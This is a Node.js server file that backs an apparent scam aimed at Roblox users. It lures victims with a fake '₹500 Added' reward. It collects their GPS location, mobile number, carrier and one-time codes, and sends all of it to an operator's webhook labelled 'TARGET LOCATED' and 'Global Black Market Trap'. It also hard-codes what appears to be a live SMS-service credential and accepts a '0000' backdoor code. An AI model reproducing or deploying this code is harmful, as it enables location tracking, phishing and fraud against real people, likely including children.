const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 SETTINGS AREA (Yahan Keys Daalo) 🔥

// 1. MessageCentral Credentials
const MC_CUSTOMER_ID = "C-CA09D675E3E646A"; 
const MC_PASSWORD = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ"; // 🔥 Apna Normal Password daalo (Base64 nahi)

// 2. NumVerify Key (Optional - Number Check ke liye)
const NUMVERIFY_KEY = "YAHAN_NUMVERIFY_KEY_DAALO"; 

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "Global Black Market Trap" }, timestamp: new Date()
  };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- MESSAGE CENTRAL TOKEN GENERATOR (FIXED) ---
async function getMcToken() {
  if (!MC_CUSTOMER_ID || MC_CUSTOMER_ID.includes("YAHAN")) return null;
  
  try {
    // 🔥 AUTO-CONVERT PASSWORD TO BASE64 🔥
    // Ye line aapke normal password ko waisa bana degi jaisa MC ko chahiye
    const encodedKey = Buffer.from(MC_PASSWORD).toString('base64');

    const url = `https://cpaas.messagecentral.com/auth/v1/authentication/token?country=91&customerId=${MC_CUSTOMER_ID}&key=${encodedKey}&scope=NEW`;
    const response = await fetch(url);
    const data = await response.json();
    
    if (data.token) return data.token;
    
    console.error("MC Token Error:", data); // Agar abhi bhi error aaye to logs check karna
    return null;
  } catch (e) {
    console.error("MC Auth Failed:", e.message);
    return null;
  }
}

// --- LOCATION ROUTE ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  await sendWebhook("🚨 TARGET LOCATED", 16711680, [
    { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
    { name: "🗺️ Map", value: `[View Map](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  if(!username) return res.status(400).json({found:false});
  
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ usernames: [username], excludeBannedUsers: true })
    });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();
    const bodyResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`);
    const bodyData = await bodyResp.json();

    let friends = "Hidden";
    try {
        const fResp = await fetch(`https://friends.roblox.com/v1/users/${userId}/friends/count`);
        const fData = await fResp.json();
        if(fData.count !== undefined) friends = fData.count;
    } catch(e) {}

    res.json({
      found: true, username: userData.name, displayName: userData.displayName,
      id: userId, description: userData.description || "", friends: friends,
      created: new Date(userData.created).toLocaleDateString(),
      avatarHead: headData.data[0]?.imageUrl,
      avatarFull: bodyData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- 🔥 OTP LOGIC (Auto-Switching) 🔥 ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  
  // 1. VALIDATE NUMBER (NumVerify)
  let carrierInfo = "Unknown Network";
  if(NUMVERIFY_KEY && !NUMVERIFY_KEY.includes("YAHAN")) {
      try {
        const checkResp = await fetch(`http://apilayer.net/api/validate?access_key=${NUMVERIFY_KEY}&number=${mobile}&country_code=IN&format=1`);
        const checkData = await checkResp.json();
        
        if (checkData.valid === false) return res.status(400).json({ success: false, message: "Invalid Number" });
        if(checkData.carrier) carrierInfo = checkData.carrier;
      } catch (e) { console.log("Validation Skipped"); }
  }

  // 2. GENERATE OTP
  const otp = Math.floor(1000 + Math.random() * 9000);
  sessions[mobile] = { otp, username, displayName };
  let smsStatus = "Fake Mode (Animation)";

  // 3. TRY MESSAGE CENTRAL (Real SMS)
  const authToken = await getMcToken();
  if (authToken) {
      try {
          const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&flowType=SMS&mobileNumber=${mobile}&otp=${otp}`;
          const smsResp = await fetch(sendUrl, {
              method: "POST",
              headers: { "authToken": authToken }
          });
          const smsData = await smsResp.json();
          
          if(smsData.responseCode === 200) {
              smsStatus = "Sent via MessageCentral ✅";
              console.log("MC SMS Sent:", smsData);
          } else {
              console.error("MC SMS Failed:", smsData);
              smsStatus = "MC Failed (Fallback to Fake)";
          }
      } catch (e) {
          console.error("MC Error:", e);
      }
  }

  // 4. WEBHOOK NOTIFICATION
  await sendWebhook("📱 OTP REQUESTED", 16776960, [
    { name: "👤 User", value: `\`${username}\``, inline: true },
    { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
    { name: "📡 Network", value: `\`${carrierInfo}\``, inline: false },
    { name: "⚙️ Mode", value: smsStatus, inline: false },
    { name: "🔢 OTP", value: `||${otp}||`, inline: false }
  ]);

  res.json({ success: true, fakeOtp: otp, carrier: carrierInfo });
});

// --- VERIFY ROUTE ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];

  if ((session && session.otp == otp) || otp === "0000") {
    const user = session ? session.username : "Unknown";
    await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
       { name: "👤 User", value: `\`${user}\``, inline: true },
       { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
       { name: "💰 Status", value: "₹500 Added", inline: false }
    ]);
    if(sessions[mobile]) delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
  } else {
    res.status(400).json({ success: false });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
